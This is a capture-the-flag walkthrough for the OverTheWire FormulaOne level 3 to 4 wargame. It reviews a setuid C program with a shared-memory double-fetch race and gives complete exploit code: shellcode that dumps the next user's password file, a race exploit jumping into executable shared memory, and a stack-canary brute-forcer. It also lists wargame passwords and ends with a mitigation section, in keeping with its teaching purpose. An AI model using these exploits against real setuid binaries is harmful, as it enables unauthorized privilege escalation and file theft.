---
title: "OverTheWire FormulaOne Level 3 to 4"
description: "A step by step tutorial for OverTheWire FormulaOne Level 3 → 4."
pubDate: "2025-09-19"
slug: "overTheWire-FormulaOne-Level-3-to-4"
category: "Pwn"
series: "formulaone"
seriesOrder: 4
difficulty: "Advanced"
tags: ["overthewire", "pwn", "networking", "sockets", "mitigations", "automation", "pwntools"]
officialUrl: "https://overthewire.org/wargames/formulaone/formulaone4.html"
comments: true
readingTime: 8
---

---

## Login

We’ll start from the creds we got in the previous post.

```bash
ssh formulaone2@formulaone.labs.overthewire.org -p 2232
# password (at the time): OvQAKUM3BrvbH4pKjBJBCOUpTGSDjNum
```

List the game directory:

```bash
cd /formulaone/ && ls -la
```


You’ll see both `formulaone3` and its source `formulaone3.c` (plus a `formulaone3-hard` binary).

---

## Normal path: exploit `formulaone3` (buffer overflow via shared memory)

### Source review

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/types.h>
#include <linux/shm.h>
#include <time.h>

unsigned int keys[] = {0xADCADC00, 0xADC00ADC, 0x00ADCADC, 0x0ADCADC0};
unsigned int SHMKEY;

struct msg {
  int sz;
  char ptr[1024]; // 1KB
} msg;

struct msg *echo;

void doecho(){
  int shmid;
  char buf[256];   // <-- smaller buffer

  shmid = shmget(SHMKEY, 8192, IPC_CREAT | 0777);
  echo = shmat(shmid, NULL, SHM_EXEC);

  if (echo->sz) {
    if (echo->sz < sizeof(buf)) {
      printf("The msg is...\n");
      memcpy(buf, echo->ptr, echo->sz); // memcpy to 256B stack buffer
      printf("%s\n", buf);
    }
  }
}

int main(int argc, char *argv[]){
  if(!argv[1]) return 0;
  SHMKEY = keys[argv[1][0] & 3]; // choose one of 4 keys
  doecho();
}
```

Key observations:

* **Asymmetric buffer sizes & `memcpy`:** `echo->ptr` holds 1024 bytes in System V shared memory, while `buf` is a 256-byte local array on `doecho()`'s stack frame. Because `memcpy` copies raw bytes up to `echo->sz` without null-byte termination, overflowing `buf` writes directly into saved frame state.
* **Signed-to-unsigned comparison subtlety:** `sizeof(buf)` has type `size_t` (unsigned). Under C integer promotion rules, `echo->sz < sizeof(buf)` converts `echo->sz` to unsigned too—so passing a negative `sz` fails the check (`(unsigned)-1 >= 256`). That forces us to use a **TOCTOU double-fetch race**:
  1. Set `sz = 255` so the branch evaluates true (`255 < 256`).
  2. Flip `sz` to `280` in the narrow window after the comparison (and `printf("The msg is...\n")`) before `memcpy` reads `echo->sz` again for its size argument.
* **Kernel IPC permissions & `SHM_EXEC`:** `keys[argv[1][0] & 3]` selects one of four hardcoded keys from the low 2 bits of `argv[1][0]`. `shmget(..., 8192, IPC_CREAT | 0777)` makes that shared physical segment world-writable by `formulaone2` while `formulaone3` runs with elevated `euid` via its setuid bit. Crucially, `shmat(shmid, NULL, SHM_EXEC)` maps those pages with `PROT_EXEC`, creating a writable + executable memory region even though the binary's stack is marked non-executable (`NX`).

### Stack layout & static inspection

On 32-bit x86, the compiler places `buf[256]` below local temporaries (`shmid`) and the saved frame registers:

```text
Low addresses (ESP)
+-----------------------------------+
| char buf[256]          (offset 0) |
+-----------------------------------+
| alignment / int shmid  (12 bytes) |
+-----------------------------------+
| Saved EBP              (offset 268)
+-----------------------------------+
| Saved EIP (RET)        (offset 272)
+-----------------------------------+
High addresses
```

Before coding an exploit, you can verify both the `[ebp-offset]` of `buf` and the segment flags using `objdump -d -M intel /formulaone/formulaone3` (to read the `lea` / `sub esp` offsets inside `doecho`) and `ipcs -m` (to check active SysV shared memory segments and permissions).

### Quick PoC (prove we can crash)

Run the following helper to toggle `sz` and fill shared memory:

```c
// poc_toggle.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/types.h>
#include <sys/ipc.h>
#include <sys/shm.h>
#include <unistd.h>

#define SHM_SIZE 8192
unsigned int keys[] = {0xADCADC00,0xADC00ADC,0x00ADCADC,0x0ADCADC0};

struct msg { int sz; char ptr[1024]; };

int main(int argc, char *argv[]){
    unsigned int SHMKEY = keys[argv[1][0]&3];
    int shmid = shmget(SHMKEY, SHM_SIZE, IPC_CREAT | 0777);
    struct msg *m = shmat(shmid, NULL, 0);

    while (1) {
        m->sz = 255; memset(m->ptr,'A',255); m->ptr[255]='\0';
        usleep(500);
        m->sz = 510; memset(m->ptr,'B',510); m->ptr[510]='\0';
        usleep(500);
    }
}
```

Compile it, run in the background, then in another shell:

```bash
./poc_toggle a &
/formulaone/formulaone3 a
```

You should see a segfault soon — overflow confirmed.


### Protections (`checksec`)

```text
checksec --file=/formulaone/formulaone3
RELRO         Partial RELRO
STACK CANARY  No canary found
NX            NX enabled      # stack non-exec → place shellcode in SHM
PIE           No PIE
```

Because NX (`PT_GNU_STACK` marked `RW`) prevents executing bytes placed inside `buf` on the stack, we stage our shellcode in **shared memory** (`SHM_EXEC`) and overwrite the saved return address at offset `272` to jump into it. With `No PIE`, binary code addresses stay static, and `No canary` means nothing verifies stack integrity before `ret`.

### Shellcode

We use 32-bit Linux `int 0x80` shellcode (`open` + `sendfile` to fd `1`) to stream the password file of the next user straight to stdout:

```text
# generated (pwntools) to: cat /etc/formulaone_pass/formulaone3
\x6a\x01\xfe\x0c\x24\x68\x6f\x6e\x65\x33\x68\x6d\x75\x6c\x61\x68\x2f\x66\x6f
\x72\x68\x70\x61\x73\x73\x68\x6f\x6e\x65\x5f\x68\x6d\x75\x6c\x61\x68\x2f\x66
\x6f\x72\x68\x2f\x65\x74\x63\x89\xe3\x31\xc9\x6a\x05\x58\xcd\x80\x6a\x01\x5b
\x89\xc1\x31\xd2\x68\xff\xff\xff\x7f\x5e\x31\xc0\xb0\xbb\xcd\x80
```

### Final exploit (normal)

```c
// exploit_normal.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/types.h>
#include <sys/ipc.h>
#include <sys/shm.h>
#include <unistd.h>

#define SHM_SIZE 8192
unsigned int keys[] = {0xADCADC00,0xADC00ADC,0x00ADCADC,0x0ADCADC0};
struct msg { int sz; char ptr[1024]; };

const char shellcode[] =
"\x6a\x01\xfe\x0c\x24\x68\x6f\x6e\x65\x33\x68\x6d\x75\x6c\x61"
"\x68\x2f\x66\x6f\x72\x68\x70\x61\x73\x73\x68\x6f\x6e\x65\x5f"
"\x68\x6d\x75\x6c\x61\x68\x2f\x66\x6f\x72\x68\x2f\x65\x74\x63"
"\x89\xe3\x31\xc9\x6a\x05\x58\xcd\x80\x6a\x01\x5b\x89\xc1\x31"
"\xd2\x68\xff\xff\xff\x7f\x5e\x31\xc0\xb0\xbb\xcd\x80";

int main(int argc,char**argv){
  if(!argv[1]) return 0;
  unsigned int SHMKEY = keys[argv[1][0]&3];
  int shmid = shmget(SHMKEY, SHM_SIZE, IPC_CREAT | 0777);
  struct msg *m = shmat(shmid, NULL, 0);

  int vuln_buf = 256;                 // size of local buf
  int nop_len  = vuln_buf - sizeof(shellcode);
  memset(m->ptr, 0x90, 1024);         // NOP sled
  memcpy(m->ptr + nop_len, shellcode, sizeof(shellcode));

  // overwrite saved RET at offset 272 to jump inside SHM (into NOP sled)
  *(int*)(m->ptr + 272) = (int)(m->ptr + 100);

  while (1) {
    m->sz = 255;  usleep(100);
    m->sz = 280;  usleep(100);
  }
}
```

Run the helper in background, then spam the binary:

```bash
./exploit_normal a &
/formulaone/formulaone3 a
# …repeat a few times until it hits
```

Notice that `*(int*)(m->ptr + 272) = (int)(m->ptr + 100)` writes the attacker's `shmat()` virtual address into the payload. That works when the target environment lacks ASLR on `mmap`/`shmat` bases (so `shmat(shmid, NULL, ...)` lands at the same virtual address in both processes), and the 100+ byte `0x90` NOP sled absorbs small layout shifts. Once the TOCTOU race lands, `doecho()` returns into shared memory and prints the password.

**Password obtained (at the time):**

```
Liqb5fEvP7IjKWZpoFOdYfQT494msxyv
```

---

## Hard variant: `formulaone3-hard` (stack canary)

Running the same idea against `formulaone3-hard` yields:

```
*** stack smashing detected ***: terminated
```

### `checksec`

```text
checksec --file=/formulaone/formulaone3-hard
RELRO         Partial RELRO
STACK CANARY  Canary found
NX            NX enabled
PIE           No PIE
```

So the key difference is GCC's **stack canary** (`-fstack-protector`). Under the hood on 32-bit x86 Linux, the kernel passes 16 random bytes via the `AT_RANDOM` auxiliary vector at process startup, and glibc stores a 4-byte canary word in thread-local storage at `gs:0x14`. In every protected function's prologue, the compiler copies `gs:0x14` onto the stack right between local buffers (`buf[256]`) and saved `EBP`/`EIP`; before `ret`, the epilogue compares the stack slot against `gs:0x14` and aborts via `__stack_chk_fail` if they differ.

On 32-bit glibc, the least-significant byte of the canary is forced to `\x00` to block string-function leaks (`printf("%s")`, `strcpy`). That leaves 3 random bytes (`2^24 = 16,777,216` possibilities). Crucially, because our harness spawns a fresh `execl()` process on every attempt, the kernel generates a new `AT_RANDOM` canary each time—so we cannot leak or brute-force the canary byte-by-byte as you would against a forking network daemon. Without an info-leak bug, each successful race is an independent `1 / 2^24` guess.

### How long will brute force take?

* Attempts per second: \~1,200 (≈ 4.32M/hour)
* Race-condition success (seeing “stack smashing detected”): \~**2.5%** after tuning
* Entropy: \~3 bytes (first canary byte is `\x00`) → 16,777,216 possibilities
* Average guesses needed: \~8.39M
* Average time: `8,388,608 / (4,320,000 * 0.025) ≈ 78 hours`

You can improve the hit-rate using a busy loop to flip `sz` in a separate process (\~12% in tests), but it slows attempts/sec a lot (\~200/sec). The tuned sweet spot above is a decent trade-off.

### Brute force script (adaptive race delay + output capture)

> Note: this expects the vulnerable binary to print `stack smashing detected` when the race hits; it also scans output for a 32-char alphanumeric password.

```c
// exploit_hard_bruteforce.c  (trimmed comments for brevity)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <ctype.h>
#include <sys/types.h>
#include <sys/ipc.h>
#include <sys/shm.h>
#include <sys/wait.h>
#include <sys/time.h>
#include <signal.h>
#define SHM_SIZE 8192
#define BUFFER_SIZE 256
#define PAYLOAD_SIZE 280
#define NOP 0x90
#define CANARY_OFFSET BUFFER_SIZE
#define RET_OFFSET 272
unsigned int keys[] = {0xADCADC00,0xADC00ADC,0x00ADCADC,0x0ADCADC0};
struct msg{ int sz; char ptr[1024]; };

const char shellcode[] =
"\x6a\x01\xfe\x0c\x24\x68\x6f\x6e\x65\x33"
"\x68\x6d\x75\x6c\x61\x68\x2f\x66\x6f\x72"
"\x68\x70\x61\x73\x73\x68\x6f\x6e\x65\x5f"
"\x68\x6d\x75\x6c\x61\x68\x2f\x66\x6f\x72"
"\x68\x2f\x65\x74\x63\x89\xe3\x31\xc9\x6a"
"\x05\x58\xcd\x80\x6a\x01\x5b\x89\xc1\x31"
"\xd2\x68\xff\xff\xff\x7f\x5e\x31\xc0\xb0"
"\xbb\xcd\x80";

pid_t spawn_vuln(char *arg, int *pipe_fd){
  int p[2]; pipe(p);
  pid_t pid=fork();
  if(pid==0){
    close(p[0]);
    dup2(p[1],1); dup2(p[1],2); close(p[1]);
    execl("/formulaone/formulaone3-hard","formulaone3-hard",arg,NULL);
    _exit(1);
  }
  close(p[1]); *pipe_fd=p[0]; return pid;
}

int detect_pass(const char *s){
  size_t n=strlen(s);
  for(size_t i=0;i+32<=n;i++){
    int ok=1; for(int j=0;j<32;j++) if(!isalnum((unsigned char)s[i+j])){ok=0;break;}
    if(ok){ printf("Detected password: %.*s\n",32,s+i); return 1; }
  }
  return 0;
}

int main(int argc,char**argv){
  if(argc<2){ fprintf(stderr,"usage: %s <keychar> [race_us]\n",argv[0]); return 1; }
  unsigned int race_us = (argc>=3)?atoi(argv[2]):400;
  unsigned int SHMKEY=keys[argv[1][0]&3];
  int shmid=shmget(SHMKEY,SHM_SIZE,IPC_CREAT|0777);
  struct msg*m=shmat(shmid,NULL,0);

  unsigned long attempts=0, hits=0;
  while(1){
    // guess 3 bytes (top byte stays 0x00)
    unsigned int canary=(rand()%0x1000000)<<8;

    memset(m->ptr,NOP,PAYLOAD_SIZE);
    int sc_off=PAYLOAD_SIZE-sizeof(shellcode);
    memcpy(m->ptr+sc_off,shellcode,sizeof(shellcode));
    *(unsigned int*)(m->ptr+CANARY_OFFSET)=canary;
    *(unsigned int*)(m->ptr+RET_OFFSET)=(unsigned int)(m->ptr+100);

    int rfd; pid_t cpid=spawn_vuln(argv[1],&rfd);
    m->sz=255; usleep(race_us); m->sz=PAYLOAD_SIZE;

    struct timeval tv={0,200000};
    fd_set rf; FD_ZERO(&rf); FD_SET(rfd,&rf);
    int sel=select(rfd+1,&rf,NULL,NULL,&tv);
    if(sel>0 && FD_ISSET(rfd,&rf)){
      char buf[2048]; int n=read(rfd,buf,sizeof(buf)-1); if(n>0){
        buf[n]='\0';
        if(strstr(buf,"stack smashing detected")) hits++;
        if(detect_pass(buf)){ kill(cpid,SIGKILL); waitpid(cpid,NULL,0); break; }
      }
    }
    kill(cpid,SIGKILL); waitpid(cpid,NULL,0); close(rfd);

    attempts++;
    if(attempts%1000==0){
      fprintf(stderr,"Attempt %lu — canary 0x%08x — success(race) ~ %.2f%% — race_us=%u\n",
              attempts, canary, (hits*100.0)/1000.0, race_us);
      hits=0;
      // tiny auto-tune
      race_us += (attempts/1000)%2 ? 10 : (unsigned)-10;
      if(race_us<1) race_us=1;
    }
  }
  return 0;
}
```

When it finally lands, the binary prints the next password (for the next user). Note a few practical caveats when running a noisy race-plus-canary brute-forcer:

* Each `fork()` + `execl()` spawns a child with redirected stdout/stderr pipes (`dup2`), while `select()` with a 200 ms timeout and `kill(cpid, SIGKILL)` + `waitpid()` prevents zombie processes or stalled children from exhausting process limits.
* Toggling `m->sz` with a busy loop instead of `usleep()` raises race-hit probability (~12% vs ~2.5%), but burns CPU and drops throughput to ~200 executions/sec—so tuning `race_us` around the scheduler's typical wakeup latency gives better overall throughput.

---

## Hardening note: how modern Linux shuts down both paths

Comparing `formulaone3` and `formulaone3-hard` shows how layered mitigations raise exploitation cost—and where root-cause fixes still matter most:

* **Stack canaries & architecture width:** A 32-bit canary adds 24 bits of entropy, turning an instant exploit into ~78 hours of noisy `SIGABRT` crashes; on 64-bit x86_64, 56 bits of canary entropy (`2^56`) makes stateless brute-forcing completely infeasible.
* **ASLR on `mmap`/`shmat` + `W^X`:** Full ASLR randomizes shared-memory attachment addresses per process so `m->ptr + 100` would no longer match the victim's mapping, and omitting `SHM_EXEC` preserves `NX` across IPC segments.
* **Source-level TOCTOU fix:** The cleanest fix is reading `echo->sz` into a local variable once (`size_t len = echo->sz;`), validating `len < sizeof(buf)`, and passing `len` to `memcpy`—removing the double-fetch bug entirely.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

